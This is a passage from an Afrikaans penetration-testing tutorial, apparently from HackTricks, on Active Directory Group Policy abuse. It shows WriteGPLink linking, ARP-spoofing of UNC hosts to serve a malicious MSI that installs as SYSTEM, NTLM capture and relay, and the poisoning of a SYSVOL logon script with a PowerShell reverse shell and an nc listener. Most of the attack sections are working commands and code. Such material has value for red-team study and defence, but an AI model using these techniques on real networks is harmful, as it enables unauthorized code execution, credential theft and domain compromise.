Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Wag vir replikasie van die Configuration-partisie en beleidverversing, en verifieer dan die **resulterende beleid op die teiken-DC**, nie net die `gPLink`-waarde nie. Die pad misluk as die teiken nie toegang tot die kinderdomein-GPO kan kry nie of uitgefiltreer word. Vir die konteks van die vertrouensgrens, sien [eskalering van bosvoorregte](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + UNC-padkaping (ARP-spoofing)

`WriteGPLink` oor ’n OU/domein laat jou toe om die `gPLink`-kenmerk van die teikenhouer te wysig en **’n bestaande GPO af te dwing** sonder om die GPO self te wysig. Dit raak interessant wanneer die gekoppelde GPO reeds na afgeleë inhoud via **UNC-paaie** verwys (`\\HOST\share\...`), omdat geverifieerde gebruikers **SYSVOL** kan lees en vanlyn na herbruikbare beleide kan soek.<sup>[[11]](#references)</sup>

Werkvloei op hoë vlak:

1. Gebruik BloodHound om ’n prinsipaal met `WriteGPLink` oor ’n OU te identifiseer en rekenaars/gebruikers binne daardie OU te inventariseer.
2. Kloon `SYSVOL` slegs-leesbaar en ontleed GPO’s om te soek na **sagteware-installasie**, **skyfkarterings** (`Drives.xml`) en **aanmeld-/opstartskripte** wat na UNC-paaie verwys.
3. Verkies beleide wat na ’n **direkte gasheernaam** wys (byvoorbeeld `\\DC02\share\pkg.msi`) eerder as DFS-/domeinnaamruimtepaaie, omdat gasheernaamgebaseerde paaie makliker met L2-spoofing herlei kan word.
4. Voeg die gekose GPO-GUID by die teiken-OU se `gPLink`, sodat die slagoffer daardie reeds bestaande beleid verwerk.
5. ARP-spoof die UNC-gasheer op dieselfde uitsaaidomein en koppel sy IP plaaslik (`ip addr add <target_ip>/32 dev <iface>`), sodat die slagoffer se SMB-verkeer jou gasheer bereik.
6. Bedien die verwagte pad/lêernaam vanaf ’n aanvaller se SMB-bediener (byvoorbeeld `smbserver.py`) en wag vir normale beleidsverwerking.

Voorbeeld van `SYSVOL`-versameling en GPO-korrelasie:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Koppel die bestaande GPO aan die teiken-OU:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Kaping van UNC vir sagteware-installasie -> SYSTEM

As die gekoppelde GPO ’n MSI vanaf ’n UNC-pad ontplooi, sal die kliënt dit tydens **rekenaaropstart** ophaal en dit as **`NT AUTHORITY\SYSTEM`** installeer. Deur die verwysde gasheer te bedrieg en ’n kwaadwillige MSI onder dieselfde **deelpad/naam** aan te bied, kan jy `WriteGPLink` in kode-uitvoering as SYSTEM omskep **sonder om SYSVOL te wysig**.

Belangrike beperkings:

- **Tydsberekening is belangrik**: die nuwe skakel word tydens beleidsverfrissing opgemerk (gewoonlik ongeveer 90 minute later), maar **Sagteware-installasie** word gewoonlik tydens **herlaai** geaktiveer.
- Windows Installer hou gewoonlik die ontplooiing na met die pakket se **`ProductCode`**. As die produk reeds geïnstalleer is, kan die ontplooiing oorgeslaan word.
- Om te voorkom dat die installeerder dit verwerp, wysig die skelm-MSI sodat sy **`ProductCode`** en **`PackageCode`** ooreenstem met dié van die wettige pakket wat die GPO verwag.
- Ou `.aas`-advertensielêers kan in `SYSVOL` agterbly; bevestig dus dat die ontplooiing steeds aktief lyk voordat jy daarop staatmaak.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Kaping van aandrywingkartering-UNC -> NTLM-vaslegging / WebDAV-aflos

GPP-aandrywingkarterings in `Drives.xml` veroorsaak dat gebruikers tydens aanmelding of herverbinding by die ingestelde UNC-pad staaf. As jy die verwysde gasheer bedrieg, kan jy **NetNTLMv2** vaslê. As SMB doelbewus laat misluk word, kan Windows weer oor **WebDAV** probeer en **NTLM oor HTTP** stuur, wat aflosse na **LDAP(S)**, **AD CS** of **SMB** baie buigsaamer maak.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Kaping van aanmeld-/opstartscripte via UNC

Dieselfde patroon geld vir scripte wat op UNC-gashere staan en in `SYSVOL` ontdek is:

- **Aanmeldscripte** word gewoonlik in die **gebruiker** -konteks uitgevoer.
- **Opstartscripte** word gewoonlik in die **rekenaar-/SYSTEM** -konteks uitgevoer.

As die scriptpad na ’n gasheernaam wys wat bedrieg kan word, herlei die UNC-gasheer en bied vervangende scriptinhoud vanaf die verwagte ligging aan.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Vergiftiging van aanmeldscripte in SYSVOL/NETLOGON

Skryfbare paaie onder `\\<dc>\SYSVOL\<domain>\scripts\` of `\\<dc>\NETLOGON\` laat toe dat daar met aanmeldscripte gepeuter word wat tydens gebruikersaanmelding via GPO uitgevoer word. Dit lewer kode-uitvoering in die sekuriteitskonteks van gebruikers wat aanmeld.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Soek aanmeldscripte
- Gaan gebruikerskenmerke na vir ’n ingestelde aanmeldscript:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Deursoek domeinaandele om kortpaaie of verwysings na scripte op te spoor:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Ontleed `.lnk`-lêers om te bepaal waarheen teikens wys wat na SYSVOL/NETLOGON lei (’n nuttige DFIR-truuk, en vir aanvallers sonder direkte GPO-toegang):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound wys die gebruikerobjek se aanmeldscriptkenmerk `scriptPath` wanneer dit teenwoordig is. Aanmeldscripte wat deur GPO ingestel is, is ’n afsonderlike beleidsverwysing; gaan dus ook die toepaslike GPO na.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Bevestig skryftoegang (moenie op aandelyste staatmaak nie)
Outomatiese hulpmiddels kan SYSVOL/NETLOGON as leesalleen aandui, selfs wanneer die spesifieke skrip ’n ander NTFS-ACL het. Begin met leesalleen-inspeksie van daardie lêer en sy ouergids; ooreenstemmende Allow-ACE’s bly moontlike kandidate, want effektiewe SMB- en NTFS-toegang, Deny-ACE’s en die huidige token speel almal ’n rol:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

’n Gemagtigde skryftoets moet op die spesifieke teiken afgestem en omkeerbaar wees, met die oorspronklike skrip gerugsteun en herstel. Moenie ’n werkende aanmeldskrip oorskryf bloot om toegang te toets nie; ’n suksesvolle skryfpoging kan tydens die volgende gebruiker se aanmelding uitgevoer word.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Vergiftig ’n VBScript-aanmeldskrip vir RCE
Voeg ’n opdrag by wat ’n PowerShell-omgekeerde dop begin (genereer dit vanaf revshells.com) en behou die oorspronklike logika om te voorkom dat sakefunksies ontwrig word:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Luister op jou gasheer en wag vir die volgende interaktiewe aanmelding:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- Uitvoering vind plaas onder die aanmeldende gebruiker se token (nie SYSTEM nie). Die omvang is die GPO-skakel (OU, werf, domein) wat daardie skrip toepas.
- Maak ná gebruik skoon deur die oorspronklike inhoud/tydstempels te herstel.


## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Misbruik van Active Directory-ACL’s/ACE’s](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Bevoorregte rekeninge en tokenvoorregte](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – Die opdatering van ACL-aanvalspaaie](https://wald0.com/?p=112)
- [4] [ActiveDirectoryRights-enumerasie - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Verhoging van voorregte met ACL’s in Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Skandeer vir Active Directory-voorregte en bevoorregte rekeninge](https://adsecurity.org/?p=3658)
- [7] [ActiveDirectoryAccessRule-konstrueerder - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – AD-kenmerk-/UAC-bewerkings vanaf Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (groeplidmaatskap)](https://www.samba.org/)
- [10] [HTB Puppy: misbruik van AD-ACL’s, kraking van KeePassXC Argon2 en DPAPI-dekripsie tot by DC-administrateur](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - ARP Around and Find Out: Kaping van GPO-UNC-paaie vir kode-uitvoering en NTLM-relêring](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: misbruik van Active Directory-GPO’s deur NTLM-relêring, en meer](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU wat lag? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: misbruik van verborge aanvalsvectors in Organisatoriese Eenhede se ACL’s in Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Simulering van wettige Active Directory-dienste op die netwerk: die geval van GPO-uitbuiting](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — OU-beweging en misbruik van geërfde ACL’s](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [SID-filter as sekuriteitsgrens tussen domeine? (Deel 4) - GPO-aanval op ’n werf](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Werf ongekaart: Active Directory-werwe opspoor en aanval](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Groepbeleidomvang in Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
